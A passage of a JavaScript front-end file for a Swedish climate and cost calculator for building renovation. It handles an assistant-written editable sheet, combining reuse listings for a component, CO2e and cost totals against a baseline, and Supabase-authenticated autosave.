  return taken.sort((a, b) => b.at - a.at).reduce((s, t) =>
    s.slice(0, t.at) + '{' + '{' + t.id + '}' + '}' + s.slice(t.at + t.len), out);
}

// Every place `figure` stands on its own, not inside a longer number or word.
function _figuresAt(text, figure) {
  const found = [];
  for (let at = text.indexOf(figure); at >= 0; at = text.indexOf(figure, at + 1)) {
    const before = text.charAt(at - 1), after = text.charAt(at + figure.length);
    if (!/[\d.,−-]/.test(before) && !/[\p{L}\p{N}]/u.test(after)) found.push(at);
  }
  return found;
}

function openSheetHtml(sheet, st) {
  const blocks = (sheet && Array.isArray(sheet.blocks)) ? sheet.blocks : [];
  let html = '<div class="open-sheet">';
  if (!blocks.length) {
    html += '<div class="sheet-empty"><p>Bladet är tomt. Ställ en fråga i chatten, så skriver Aida svaret här, '
      + 'med källa för varje tal eller en märkt uppskattning. Du kan också skriva egna anteckningar.</p></div>';
  }
  html += blocks.map(b => sheetBlockHtml(b, st)).join('');
  html += '<div class="sheet-add">' + (sheetDraft && sheetDraft.id === 'new'
    ? '<textarea class="note-input" rows="3" placeholder="Skriv en anteckning" oninput="sheetDraft.value = this.value">'
      + esc(sheetDraft.value) + '</textarea>'
      + '<div class="note-actions"><button type="button" class="btn" onclick="saveNote()">Spara</button> '
      + '<button type="button" class="btn btn-secondary" onclick="cancelSheetEdit()">Avbryt</button></div>'
    : '<button class="btn btn-secondary" onclick="startNote()">Lägg till anteckning</button>'
      + (blocks.some(b => b.type !== 'suggestion')
        ? ' <button type="button" class="btn btn-secondary" onclick="downloadSheetDocx(this)">Ladda ner som Word</button>'
        : '')) + '</div>';
  return html + '</div>';
}

// The sheet as a Word document (§13.8). The server writes it from the sheet and
// from the calculation as it is shown here, overrides laid on, so the document
// says what the screen says. A suggestion Aida has not had accepted stays out.
async function downloadSheetDocx(btn) {
  if (!state.sheet) return;
  const st = effectiveState(state);
  btn.disabled = true;
  btn.textContent = 'Skapar dokument...';
  try {
    const r = await authFetch('/api/sheet/docx', {method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({sheet: state.sheet, state: {project: st.project, baseline: st.baseline,
        alternatives: st.alternatives, selections: st.selections, reportMarkdown: st.reportMarkdown ? fullReportMarkdown(st) : st.reportMarkdown}})});
    if (!r.ok) {
      const d = await r.json().catch(() => ({}));
      addMsg('Word-dokumentet gick inte att skapa: ' + esc(d.error || ('fel ' + r.status)), 'system');
      return;
    }
    const blob = await r.blob();
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = 'Aida_blad_' + new Date().toISOString().slice(0, 10) + '.docx';
    a.click();
  } catch (e) {
    addMsg('Word-dokumentet gick inte att skapa: ' + esc(e.message), 'system');
  } finally {
    btn.disabled = false;
    btn.textContent = 'Ladda ner som Word';
  }
}

function startNote() {
  sheetDraft = {id: 'new', value: ''};
  renderSheet();
  const box = document.querySelector('.sheet-add textarea');
  if (box) box.focus();
}

function saveNote() {
  const text = sheetDraft && sheetDraft.id === 'new' ? String(sheetDraft.value).trim() : '';
  sheetDraft = null;
  if (text) addNote(text);
  else renderSheet();
}

function cancelSheetEdit() {
  sheetDraft = null;
  renderSheet();
}

// Removing, accepting and declining wait while Aida answers: her reply is read
// from the sheet sent with the question, so it would bring back a block removed
// in between. A new note is safe, since mergeSheet carries it over.
function _sheetBusy() {
  if (!_runInFlight) return false;
  addMsg('Aida svarar just nu. Gör ändringen när svaret har kommit, så skriver svaret inte över den.', 'system');
  return true;
}

function editSheetBlock(id) {
  const block = ((state.sheet && state.sheet.blocks) || []).find(b => b.id === id);
  if (!block || !['text', 'table', 'note'].includes(block.type)) return;
  const byId = _claimsById(block);
  const c = block.content || {};
  // The version the editor's text is made from. Aida may rewrite the block before
  // Save, and the words being typed still belong to this one.
  const base = JSON.parse(JSON.stringify({content: c, claims: block.claims || []}));
  sheetDraft = block.type === 'table'
    ? {id, base, value: {columns: (c.columns || []).map(t => editableText(t, byId)),
                         rows: (c.rows || []).map(r => r.map(t => editableText(t, byId)))}}
    : {id, base, value: block.type === 'note' ? (c.markdown || '') : editableText(c.markdown, byId)};
  renderSheet();
  const field = document.querySelector('#blk-' + id + ' textarea, #blk-' + id + ' input');
  if (field) field.focus();
}

function draftCell(input) {
  if (!sheetDraft || !sheetDraft.value || !Array.isArray(sheetDraft.value.rows)) return;
  const r = parseInt(input.dataset.r, 10), c = parseInt(input.dataset.c, 10);
  if (r < 0) sheetDraft.value.columns[c] = input.value;
  else if (sheetDraft.value.rows[r]) sheetDraft.value.rows[r][c] = input.value;
}

// An edited block of Aida's becomes the user's: user_edited, which the server
// reads as "suggest, do not overwrite". Saving without a change changes nothing.
// If Aida rewrote the block while the editor was open, the user's words are saved
// against the version they were typed into, and hers goes beside it as a
// suggestion (§13.5), the way the server would have placed it.
function saveSheetEdit() {
  if (!sheetDraft) return;
  if (sheetDraft.id === 'new') { saveNote(); return; }
  if (_sheetBusy()) return;
  const sheet = state.sheet;
  const index = ((sheet && sheet.blocks) || []).findIndex(b => b.id === sheetDraft.id);
  if (index < 0) { cancelSheetEdit(); return; }
  const block = sheet.blocks[index], v = sheetDraft.value;
  const base = sheetDraft.base || {content: block.content || {}, claims: block.claims || []};
  const moved = block.type !== 'note' && JSON.stringify([block.content || {}, block.claims || []])
    !== JSON.stringify([base.content, base.claims]);
  const c = base.content, byId = _claimsById(base);
  let content;
  if (block.type === 'table') {
    content = {columns: v.columns.map((t, i) => restoreRefs(String(t).trim(), (c.columns || [])[i], byId)),
               rows: v.rows.map((row, r) => row.map((t, i) => restoreRefs(String(t).trim(), ((c.rows || [])[r] || [])[i], byId)))};
  } else if (block.type === 'note') {
    content = {markdown: String(v).trim()};
  } else {
    content = {markdown: restoreRefs(String(v).trim(), c.markdown, byId)};
  }
  sheetDraft = null;
  if (block.type !== 'table' && !content.markdown) {
    _dropBlock(sheet, block.id);
    scheduleAutoSave();
  } else if (JSON.stringify(content) !== JSON.stringify(c)) {
    sheet.blocks[index] = Object.assign({}, block, {content, claims: base.claims,
                                                    user_edited: block.author !== 'user' || !!block.user_edited,
                                                    at: new Date().toISOString()});
    if (moved) _suggestBeside(sheet, block);
    scheduleAutoSave();
  }
  renderSheet();
}

// `aidas` is a version of a block the user has since made their own. It goes
// right after the block as Aida's suggestion, replacing any earlier one.
function _suggestBeside(sheet, aidas) {
  sheet.blocks = sheet.blocks.filter(b => !(b.type === 'suggestion' && (b.content || {}).target === aidas.id));
  sheet.seq = Math.max(sheet.seq || 0, maxBlockId(sheet)) + 1;
  const at = sheet.blocks.findIndex(b => b.id === aidas.id);
  sheet.blocks.splice(at + 1, 0, {id: 'b' + sheet.seq, type: 'suggestion', author: 'aida', user_edited: false,
    content: {target: aidas.id, type: aidas.type, content: aidas.content || {}}, claims: aidas.claims || [],
    at: new Date().toISOString()});
}

// A block goes together with the suggestion written for it: left behind, its
// Godta would have nothing to replace.
function _dropBlock(sheet, id) {
  sheet.blocks = sheet.blocks.filter(b => b.id !== id && !(b.type === 'suggestion' && (b.content || {}).target === id));
}

function removeSheetBlock(id) {
  if (_sheetBusy() || !state.sheet) return;
  _dropBlock(state.sheet, id);
  if (sheetDraft && sheetDraft.id === id) sheetDraft = null;
  renderSheet();
  scheduleAutoSave();
}

// Accepted, the words are the user's choice, so the block stays theirs and
// Aida's next change to it is a suggestion again.
function acceptSuggestion(id) {
  if (_sheetBusy() || !state.sheet) return;
  const sheet = state.sheet;
  const sug = sheet.blocks.find(b => b.id === id && b.type === 'suggestion');
  if (!sug) return;
  const c = sug.content || {};
  const index = sheet.blocks.findIndex(b => b.id === c.target);
  if (index >= 0 && sheet.blocks[index].type === c.type) {
    sheet.blocks[index] = Object.assign({}, sheet.blocks[index], {content: c.content, claims: sug.claims || [],
                                                                  user_edited: true, at: new Date().toISOString()});
  }
  sheet.blocks = sheet.blocks.filter(b => b.id !== id);
  renderSheet();
  scheduleAutoSave();
}

function declineSuggestion(id) {
  if (_sheetBusy() || !state.sheet) return;
  state.sheet.blocks = state.sheet.blocks.filter(b => b.id !== id);
  renderSheet();
  scheduleAutoSave();
}

// The id comes from the counter the server also uses, so a note written here and
// a block Aida adds in the next turn cannot share one.
function addNote(text) {
  if (!state.sheet || !Array.isArray(state.sheet.blocks)) state.sheet = emptySheet();
  const sheet = state.sheet;
  sheet.seq = Math.max(sheet.seq || 0, maxBlockId(sheet)) + 1;
  sheet.blocks.push({id: 'b' + sheet.seq, type: 'note', author: 'user', user_edited: false,
                     content: {markdown: text}, claims: [], at: new Date().toISOString()});
  renderSheet();
  scheduleAutoSave();
}

function renderSheet() {
  const st = effectiveState(state);
  // Chatt is the open sheet (§13.6): the calculation's sections that have content
  // are model blocks on it, and the ones still waiting follow it once a project
  // exists. Aida's reply redraws the sheet. An open editor keeps its text through
  // sheetDraft, and the caret comes back to it too.
  if (isDoc()) state.sheet = withModelBlocks(state.sheet, st);
  const active = document.activeElement;
  const typing = !!sheetDraft && !!active && typeof active.closest === 'function' && !!active.closest('.open-sheet');
  const left = isDoc() ? sectionsLeft(state.sheet) : [];
  document.getElementById('resultContent').innerHTML = isDoc()
    ? openSheetHtml(state.sheet, st) + (st.project && left.length ? sheetHtml(st, left) : '')
    : sheetHtml(st, sectionsForMode());
  if (typing) {
    const field = document.querySelector('.open-sheet textarea, .open-sheet .sheet-cell-input');
    if (field) { field.focus(); if (field.setSelectionRange) field.setSelectionRange(field.value.length, field.value.length); }
  }
  _populateNeedsTextarea();
  bindCells();
  bindAltRows();
  bindReportDownloads();
}

// === Selection handling ===
function selectAlt(compId, altIdx, row) {
  const prevSel = state.selections[compId];
  const hadPicks = !!(prevSel && prevSel.selected_alternative
    && Array.isArray(prevSel.selected_alternative.picks) && prevSel.selected_alternative.picks.length > 1);
  row.closest('table').querySelectorAll('.alt-row').forEach(r => r.classList.remove('selected'));
  row.classList.add('selected');
  row.querySelector('input[type=radio]').checked = true;
  const comp = state.alternatives.components.find(c => c.component_id === compId);
  state.selections[compId] = altIdx === 'baseline'
    ? baselineSelection(comp, false)
    : altSelection(comp, comp.alternatives[parseInt(altIdx)]);
  // Durable intent, so a later rerun can rebind it (increment 3).
  rememberIntent(compId, comp.component_name, state.selections[compId].selected_alternative.name);
  // A row click ends a combination. The boxes are redrawn so none stays ticked.
  if (hadPicks) { refreshResults(); } else { updateSummary(); }
  scheduleAutoSave();
}

// === Multi-pick: several reuse listings for one component ===
// Johanna, April: "fönster höger och vänster" are two listings, and a component
// could only take one. A combination splits the component's need across the
// listings picked. Each reuse row's figures are computed for the WHOLE need, so
// a part is that figure scaled to its share; summing full-need figures would
// count the need twice. Only rows priced per unit for the whole need qualify:
// counted in st, and not the per-article "*" rows whose total is unknown.
function canCombine(alt, pc) {
  return !!alt && alt.alternative_type === 'reuse'
    && !String(alt.name || '').endsWith('*')
    && !!pc && String(pc.unit || '').toLowerCase() === 'st' && Number(pc.quantity) > 0
    // Parts are whole units. A split of 4.5 st would round to parts summing to
    // 5 while the figures are scaled over 4.5, overstating both by a ninth.
    && Number.isInteger(Number(pc.quantity));
}

// Split `need` across the picked listings, in pick order. Every part but the
// last takes the quantity the user gave it, or by default what the listing has
// in stock; the last takes the rest, so the parts always add up to the need.
// Earlier parts are capped so each later part keeps at least one unit.
function allocatePicks(comp, names, need, requested) {
  const alts = names
    .map(n => (comp.alternatives || []).find(a => normAltName(a.name) === normAltName(n)))
    .filter(Boolean);
  let left = Math.max(0, Math.round(Number(need) || 0));
  return alts.map((a, idx) => {
    let q;
    if (idx === alts.length - 1) {
      q = left;
    } else {
      const req = requested ? requested[normAltName(a.name)] : undefined;
      const stock = Number(a.available_quantity) > 0 ? Number(a.available_quantity) : left;
      q = (req !== undefined && req !== null && !isNaN(req)) ? Number(req) : stock;
      const cap = Math.max(0, left - (alts.length - 1 - idx));
      q = Math.max(0, Math.min(Math.round(q), cap));
    }
    left -= q;
    return {alt: a, quantity: q};
  });
}

// One selection object for a combination. The combined figures are what every
// consumer (summary, report, sheet, follow-up) already reads, so none of them
// needs to know a combination exists; `picks` carries the parts.
function combinedSelection(comp, allocs, need) {
  const n = Number(need) || 0;
  // A part without a climate figure has none to share; 0 would make the
  // combination read as a real, low total (review of the totals fixes).
  const hasFigure = v => typeof v === 'number' && Number.isFinite(v);
  const picks = allocs.map(p => ({
    name: p.alt.name,
    quantity: p.quantity,
    co2e_kg: !hasFigure(p.alt.co2e_kg) ? null : (n > 0 ? p.alt.co2e_kg * p.quantity / n : 0),
    cost_sek: n > 0 ? p.alt.cost_sek * p.quantity / n : 0,
    source: p.alt.source,
    url: p.alt.url || '',
    available_quantity: (p.alt.available_quantity === undefined ? null : p.alt.available_quantity),
  }));
  // An unpriced part makes the whole unpriced: a partial sum would read as the
  // price of the combination and understate it (same rule as summaryTotals).
  const unpriced = picks.some(p => !(p.cost_sek > 0) && p.quantity > 0);
  const priced = picks.filter(p => p.cost_sek > 0);
  // Units covered by stock across the parts, so the report's "N av M i lager"
  // caveat still fires for a combination that assumes more than Palats holds.
  const avail = picks.every(p => p.available_quantity !== null)
    ? picks.reduce((s, p) => s + Math.min(p.available_quantity, p.quantity), 0)
    : null;
  return {id: comp.component_id, name: comp.component_name,
    selected_alternative: {
      name: picks.map(p => p.name + ' × ' + p.quantity).join(' + '),
      co2e_kg: picks.some(p => p.co2e_kg === null) ? null : picks.reduce((s, p) => s + p.co2e_kg, 0),
      cost_sek: unpriced ? 0 : priced.reduce((s, p) => s + p.cost_sek, 0),
      source: picks.map(p => p.source).join('; '),
      available_quantity: avail,
      price_basis: picks.every(p => p.cost_sek > 0) ? 'listing' : '',
      gwp_basis: '',
      picks: picks},
    baseline_co2e_kg: comp.baseline_co2e_kg, baseline_cost_sek: comp.baseline_cost_sek};
}

function pickControls(cid, i, alt, pickable, pickIdx, picks, pc) {
  if (!pickable) return '';
  let html = '<label class="pick-toggle" title="Välj flera annonser för samma komponent, till exempel höger- och vänsterhängda fönster">'
    + '<input type="checkbox" data-comp="' + cid + '" data-alt="' + i + '"' + (pickIdx >= 0 ? ' checked' : '') + '> kombinera</label>';
  if (pickIdx >= 0 && picks.length > 1) {
    const p = picks[pickIdx];
    if (pickIdx < picks.length - 1) {
      html += '<span class="pick-share"><input class="pick-qty" type="number" min="0" step="1" data-comp="' + cid + '" data-alt="' + i
        + '" value="' + esc(String(p.quantity)) + '" aria-label="Antal från ' + esc(alt.name) + '"> av ' + esc(String(pc.quantity)) + ' ' + esc(pc.unit) + '</span>';
    } else {
      html += '<span class="pick-share">resten: ' + esc(String(p.quantity)) + ' ' + esc(pc.unit) + '</span>';
    }
  }
  return html;
}

function _pickContext(compId) {
  const comp = state.alternatives.components.find(c => c.component_id === compId);
  const pc = ((state.project && state.project.components) || []).find(p => p.id === compId);
  const sel = state.selections[compId];
  const chosen = sel && sel.selected_alternative;
  let names = [];
  const requested = {};
  if (chosen && Array.isArray(chosen.picks) && chosen.picks.length) {
    names = chosen.picks.map(p => p.name);
    chosen.picks.slice(0, -1).forEach(p => { requested[normAltName(p.name)] = p.quantity; });
  } else if (chosen && comp && (comp.alternatives || []).some(a => normAltName(a.name) === normAltName(chosen.name) && canCombine(a, pc))) {
    // A single reuse choice is the first part of a combination about to start.
    names = [chosen.name];
  }
  return {comp, pc, names, requested};
}

function _writePicks(compId, ctx, names, requested) {
  const {comp, pc} = ctx;
  if (!names.length) {
    delete state.selections[compId];
    if (state.selectionIntent) delete state.selectionIntent[compId];
  } else if (names.length === 1) {
    const alt = comp.alternatives.find(a => normAltName(a.name) === normAltName(names[0]));
    state.selections[compId] = bindIntent(comp, alt.name);
    rememberIntent(compId, comp.component_name, alt.name);
  } else {
    // Split in the order the table shows the rows, so the part that takes the
    // rest is always the lowest one on screen, not whichever was ticked last.
    const order = rankedAlternatives(comp).map(e => normAltName(e.alt.name));
    names = names.slice().sort((x, y) => order.indexOf(normAltName(x)) - order.indexOf(normAltName(y)));
    const sel = combinedSelection(comp, allocatePicks(comp, names, Number(pc.quantity), requested), Number(pc.quantity));
    state.selections[compId] = sel;
    rememberIntent(compId, comp.component_name, sel.selected_alternative.name, sel.selected_alternative.picks);
  }
  refreshResults();
  scheduleAutoSave();
}

function togglePick(compId, altIdx) {
  const ctx = _pickContext(compId);
  if (!ctx.comp || !ctx.pc) return;
  const alt = ctx.comp.alternatives[parseInt(altIdx)];
  if (!alt || !canCombine(alt, ctx.pc)) return;
  const key = normAltName(alt.name);
  let names = ctx.names.slice();
  if (names.some(n => normAltName(n) === key)) {
    names = names.filter(n => normAltName(n) !== key);
    delete ctx.requested[key];
  } else {
    names.push(alt.name);
  }
  _writePicks(compId, ctx, names, ctx.requested);
}

function setPickQuantity(compId, altIdx, value) {
  const ctx = _pickContext(compId);
  if (!ctx.comp || !ctx.pc || ctx.names.length < 2) return;
  const alt = ctx.comp.alternatives[parseInt(altIdx)];
  const n = Number(value);
  if (!alt || !(n >= 0)) {
    addMsg('Antalet måste vara ett heltal, noll eller större.', 'system');
    refreshResults();
    return;
  }
  ctx.requested[normAltName(alt.name)] = Math.round(n);
  _writePicks(compId, ctx, ctx.names, ctx.requested);
}

// The only place selection totals get summed. Pure, so the test suite can
// exercise it directly \u2014 updateSummary() below writes to the DOM and was
// therefore never covered, which is how the unpriced-as-zero bug survived the
// row-level fix on 2026-08-14.
//
// A selected alternative with cost_sek <= 0 has NO KNOWN PRICE. It is not free:
// the table renders it "Pris saknas", palats_client documents its price field
// as "0 if free/unknown", and an EPD-verified alternative that could not be
// web-priced survives the B1 filter at 0. Adding it as zero kronor understated
// the basket and produced a saving out of a data gap, so unpriced components are
// named and the comparison runs over the priced subset only.
//
// A per-article reuse price ("725 kr/st *") is not a known cost either, and a
// baseline without a price is the same gap on the other side: until 2026-09-30
// its 0 entered the comparison and a floor read "↑50% vs baslinje". So the
// comparison runs over the components priced on BOTH sides. Twin of
// compute_aggregate in Python.
function summaryTotals(allSels) {
  // A selection without a climate figure on either side is left out of every
  // total and named, as compute_aggregate does: counted as 0 kg it read as the
  // whole baseline saved, and undefined made the card NaN. Only real numbers
  // count, as in Python's _number ("ca 400" is not a figure).
  const isFigure = v => typeof v === 'number' && Number.isFinite(v);
  const sels = allSels.filter(c => isFigure((c.selected_alternative || {}).co2e_kg)
    && isFigure(c.baseline_co2e_kg));
  const noFigure = allSels.filter(c => sels.indexOf(c) < 0).map(c => c.name);
  const totalCo2 = sels.reduce((s,c) => s + c.selected_alternative.co2e_kg, 0);
  const blCo2 = sels.reduce((s,c) => s + c.baseline_co2e_kg, 0);
  // Costs follow the same rule: "90000" is not a price, and summed it
  // concatenated.
  const priceOf = v => isFigure(v) && v > 0;
  const hasCost = c => c.selected_alternative.price_basis === 'none_needed' || costInPart(c.id)
    || (priceOf(c.selected_alternative.cost_sek) && !(articlePrice(c.selected_alternative) > 0));
  const altPriced = sels.filter(hasCost);
  const unpriced = sels.filter(c => !hasCost(c)).map(c => c.name);
  const knownCost = altPriced.reduce((s,c) => s + c.selected_alternative.cost_sek, 0);
  // Same rule on the baseline side: a baseline component the model gave no
  // cost for is not a free component.
  const blPriced = sels.filter(c => priceOf(c.baseline_cost_sek) || costInPart(c.id));
  const blCost = blPriced.reduce((s,c) => s + c.baseline_cost_sek, 0);
  const blUnpriced = sels.filter(c => !priceOf(c.baseline_cost_sek) && !costInPart(c.id)).map(c => c.name);
  // The pairs a cost difference can be formed for.
  const priced = altPriced.filter(c => priceOf(c.baseline_cost_sek) || costInPart(c.id));
  const comparableCost = priced.reduce((s,c) => s + c.selected_alternative.cost_sek, 0);
  const comparableBl = priced.reduce((s,c) => s + c.baseline_cost_sek, 0);
  const kept = sels.filter(c => isPreserved(c.selected_alternative));
  const preservedCo2 = kept.reduce((s,c) => s + c.baseline_co2e_kg - c.selected_alternative.co2e_kg, 0);
  return {
    totalCo2: totalCo2, blCo2: blCo2, blCost: blCost, preservedCo2: preservedCo2,
    blUnpricedCount: blUnpriced.length, blUnpriced: blUnpriced,
    knownCost: knownCost, comparableCost: comparableCost, comparableBl: comparableBl,
    unpriced: unpriced, costIsPartial: unpriced.length > 0 || blUnpriced.length > 0 || noFigure.length > 0,
    pricedCount: priced.length, total: allSels.length, noFigure: noFigure,
  };
}

// Kept or repaired instead of replaced, whether the row was clicked or the user
// said so (DECISIONS 32). Twin of is_preserve_choice in Python.
function isPreserved(alt) {
  return !!alt && (alt.alternative_type === 'preserve' || String(alt.source || '').indexOf('[Bevara]') === 0);
}

// The saving in whole kilos that add up on the page: the difference between the
// two totals as printed, and the kilo rounding leaves over goes to the larger
// part. Twin of saving_split in Python.
function savingSplit(t) {
  const saving = Math.round(t.blCo2) - Math.round(t.totalCo2);
  let kept = Math.round(t.preservedCo2);
  let material = Math.round(t.blCo2 - t.totalCo2 - t.preservedCo2);
  const left = saving - kept - material;
  if (Math.abs(kept) >= Math.abs(material)) kept += left; else material += left;
  return {saving: saving, kept: kept, material: material};
}

// Where the saving comes from. Two figures that make up the third, so what was
// kept is credited as clearly as what was bought.
function savingSplitHtml(sels, t) {
  const isFigure = v => typeof v === 'number' && Number.isFinite(v);
  const counted = sels.filter(c => c.selected_alternative && isFigure(c.selected_alternative.co2e_kg)
    && isFigure(c.baseline_co2e_kg));
  const kept = counted.filter(c => isPreserved(c.selected_alternative));
  const said = kept.filter(c => c.selected_alternative.kept_by_user).map(c => c.name);
  const picked = kept.filter(c => !c.selected_alternative.kept_by_user).map(c => c.name);
  const better = counted.filter(c => !isPreserved(c.selected_alternative)
    && Math.abs(c.baseline_co2e_kg - c.selected_alternative.co2e_kg) >= 0.05).map(c => c.name);
  if (!kept.length && !better.length) return '';
  const s = savingSplit(t);
  const kg = v => (v < 0 ? '\u2212' : '') + Math.abs(v).toLocaleString('sv') + ' kg';
  const keptText = [
    said.length ? 'Behålls som du sagt: ' + esc(said.join(', ')) + '.' : '',
    picked.length ? 'Valda att behålla: ' + esc(picked.join(', ')) + '.' : '',
  ].filter(Boolean).join(' ') || 'Ingen del behålls än.';
  const betterText = better.length ? esc(better.join(', ')) + '.' : 'Inget annat material valt än.';
  const head = s.saving < 0 ? kg(-s.saving) + ' CO₂e mer än baslinjen' : kg(s.saving) + ' CO₂e mindre än baslinjen';
  return '<section class="saving-split" aria-label="Varifrån besparingen kommer">'
    + '<p class="saving-split-head">' + head + ' <span>enligt NollCO2-metoden</span></p>'
    + (s.kept > 0 && s.material > 0
      ? '<div class="saving-split-bar" aria-hidden="true"><i style="flex-grow:' + s.kept + '"></i><i style="flex-grow:' + s.material + '"></i></div>'
      : '')
    + '<dl><div class="split-kept"><dt>Bevarat</dt><dd class="figure">' + kg(s.kept) + '</dd><dd>' + keptText + '</dd></div>'
    + '<div class="split-material"><dt>Bättre materialval</dt><dd class="figure">' + kg(s.material) + '</dd><dd>' + betterText + '</dd></div></dl>'
    + '</section>';
}

function updateSummary() {
  // Effective, not stored: the cards sit a screen away from the table and
  // would otherwise show a total that no row on the page adds up to. And with
  // the baseline standing in for every component without a choice, as the
  // report counts them.
  const area = document.getElementById('summaryArea');
  if (!area || !state.alternatives) return;
  const withDefaults = Object.assign({}, state, {selections: selectionsWithDefaults(state)});
  const sels = Object.values(effectiveState(withDefaults).selections || {});
  const byDefault = sels.filter(c => c.selected_alternative && c.selected_alternative.by_default).map(c => c.name);
  const t = summaryTotals(sels);
  const co2Diff = t.totalCo2 - t.blCo2;
  const co2Pct = t.blCo2 > 0 ? Math.round(Math.abs(co2Diff) / t.blCo2 * 100) : 0;
  const co2Arrow = co2Diff <= 0 ? '\u2193' : '\u2191';
  // The value and the percentage both cover the components priced on both
  // sides, so the card never divides one set of components by another.
  const costDiff = t.comparableCost - t.comparableBl;
  const costPct = t.comparableBl > 0 ? Math.round(Math.abs(costDiff) / t.comparableBl * 100) : 0;
  const costArrow = costDiff <= 0 ? '\u2193' : '\u2191';
  // With a hole in the basket the headline is a part, not a total, and the
  // percentage compares the priced components against their own baseline.
  const costTitle = t.costIsPartial ? 'Kostnad (delsumma)' : 'Kostnad';
  // No component priced on both sides: there is no cost to show, and "0" with
  // "\u21930%" would read as a known cost with no change.
  const costKnown = t.pricedCount > 0;
  const costValue = costKnown ? Math.round(t.comparableCost).toLocaleString('sv') : '-';
  const costSub = !costKnown
    ? 'Ingen komponent har pris p\u00e5 b\u00e5da sidor'
    : t.costIsPartial
    ? 'SEK f\u00f6r ' + t.pricedCount + ' av ' + t.total + ' komponenter (' + costArrow + costPct + '% vs deras baslinje)'
    : 'SEK (' + costArrow + costPct + '% vs baslinje)';
  const costGap = (t.unpriced.length
    ? '<div style="grid-column:1/-1;font-size:12px;color:var(--kk-dark-red);margin-top:-4px">Saknar pris: '
      + esc(t.unpriced.join(', '))
      + '. Ingen prisuppgift hittades, posten \u00e4r allts\u00e5 inte gratis \u2014 n\u00e5gon totalkostnad g\u00e5r inte att ange.</div>'
    : '')
    + (t.blUnpriced.length
    ? '<div style="grid-column:1/-1;font-size:12px;color:var(--kk-dark-red);margin-top:-4px">Baslinjen saknar pris: '
      + esc(t.blUnpriced.join(', '))
      + '. Kostnaden j\u00e4mf\u00f6rs d\u00e4rf\u00f6r bara f\u00f6r komponenter med pris p\u00e5 b\u00e5da sidor.</div>'
    : '')
    + (t.noFigure.length
    ? '<div style="grid-column:1/-1;font-size:12px;color:var(--kk-dark-red);margin-top:-4px">Saknar klimatv\u00e4rde: '
      + esc(t.noFigure.join(', '))
      + '. Komponenten r\u00e4knas inte med i summorna. V\u00e4lj alternativet igen.</div>'
    : '')
    + (byDefault.length
    ? '<div class="default-choice-note" style="grid-column:1/-1;font-size:12px;color:var(--kk-gray-500);margin-top:-4px">Utan val, r\u00e4knas som konventionellt (baslinjen): '
      + esc(byDefault.join(', ')) + '.</div>'
    : '');
  area.innerHTML =
    '<div class="summary">' +
    '<div class="card' + (co2Diff <= 0 ? ' saving' : '') + '"><div class="card-title">Klimatp\u00e5verkan</div><div class="value">' + Math.round(t.totalCo2).toLocaleString('sv') + '</div><div class="sublabel">kg CO\u2082e (' + co2Arrow + co2Pct + '% vs baslinje)</div></div>' +
    '<div class="card' + (costKnown && !t.costIsPartial && costDiff <= 0 ? ' saving' : '') + '"><div class="card-title">' + costTitle + '</div><div class="value">' + costValue + '</div><div class="sublabel">' + costSub + '</div></div>' +
    '<div class="card"><div class="card-title">Baslinje</div><div class="value">' + Math.round(t.blCo2).toLocaleString('sv') + '</div><div class="sublabel">kg CO\u2082e | ' + Math.round(t.blCost).toLocaleString('sv') + ' SEK' + (t.blUnpricedCount ? ' (' + t.blUnpricedCount + ' utan pris)' : '') + '</div></div>' +
    costGap +
    '</div>' + savingSplitHtml(sels, t);
  refreshChoiceStatus();
}

// === Supabase auth + persistence ===
const HAS_SUPABASE = {{ 'true' if has_supabase else 'false' }};
const SUPABASE_URL = {{ supabase_url|tojson }};
const SUPABASE_ANON_KEY = {{ supabase_anon_key|tojson }};
let supabaseClient = null;
let currentUser = null;
let currentAnalysisId = null;
// Bumped whenever the view switches to another analysis, so a reply still on its
// way for the one left behind can tell. Merged, it would write that analysis's
// sheet and project into this one, and autosave would store the blend here.
let analysisEpoch = 0;
let isSignup = false;
let saveTimeout = null;
let saveInProgress = false;
// The save in flight, so a switch can wait for it before sending a newer edit.
let _savePromise = null;
// updated_at of the row as this window last read or wrote it. Sent with every
// PUT so the server can refuse a write from a window that has fallen behind.
let _analysisUpdatedAt = null;
// A failed save retries once on its own; after that the next edit retries.
let _saveRetryArmed = false;
// The reload that follows a save conflict, while it runs. A switch waits for it
// and then stays, so the notice explaining the reload is read on the analysis it
// is about (save review F1, 2026-10-01).
let _conflictReload = null;
// Bumped by every loadAnalysis and by createNewProject, so of two loads in flight
// only the one asked for last is drawn. Without it the slower answer won, and a
// quick second click, or a conflict reload overlapping a switch, left the
// screen on an analysis the user had already moved away from.
let _loadSeq = 0;

// Auth-aware fetch wrapper with safe JSON parsing
async function authFetch(url, options) {
  options = options || {};
  options.headers = options.headers || {};
  if (supabaseClient) {
    const sess = await supabaseClient.auth.getSession();
    if (sess.data.session) {
      options.headers['Authorization'] = 'Bearer ' + sess.data.session.access_token;
    }
  }
  const resp = await fetch(url, options);
  // Wrap .json() to catch non-JSON responses (e.g. Vercel timeout HTML pages)
  const origJson = resp.json.bind(resp);
  resp.json = async () => {
    const text = await resp.clone().text();
    try { return JSON.parse(text); }
    catch(e) {
      if (resp.status === 504 || resp.status === 502 || text.includes('FUNCTION_INVOCATION_TIMEOUT'))
        return {error: 'Analysen tog f\u00f6r l\u00e5ng tid. F\u00f6rs\u00f6k igen, eller f\u00f6renkla projektbeskrivningen.'};
      if (resp.status >= 500)
        return {error: 'Serverfel (' + resp.status + '). F\u00f6rs\u00f6k igen om en stund.'};
      return {error: 'Ov\u00e4ntat svar fr\u00e5n servern. F\u00f6rs\u00f6k igen.'};
    }
  };
  return resp;
}

// No-op when Supabase not configured
// Every timer that starts autoSave clears saveTimeout when it fires:
// flushPendingSave and the retry in autoSave both ask "is an edit still
// waiting?", and a spent handle answered yes.
function scheduleAutoSave() {
  if (!HAS_SUPABASE || !currentUser) return;
  if (saveTimeout) clearTimeout(saveTimeout);
  saveTimeout = setTimeout(() => { saveTimeout = null; return autoSave(); }, 2000);
}

// Send an edit still waiting in the debounce, to the analysis it was made in.
// Called before anything that replaces the analysis on screen. A save already
// running is awaited first: its row then lands under the analysis it came from,
// and if it fails the user hears it before leaving, not after.
// Returns false only when there was an edit and it could not be saved. A save
// that failed earlier (_saveRetryArmed stays set until one succeeds) counts as
// pending: its edit is still only in this window.
// 'conflict' when another window had saved this analysis: the reload has then
// replaced the edit, and the caller should stay to show why. A save that has not
// answered within SAVE_WAIT_MS counts as failed, so the user is asked rather than
// left waiting on a switch that never happens; the request itself keeps running
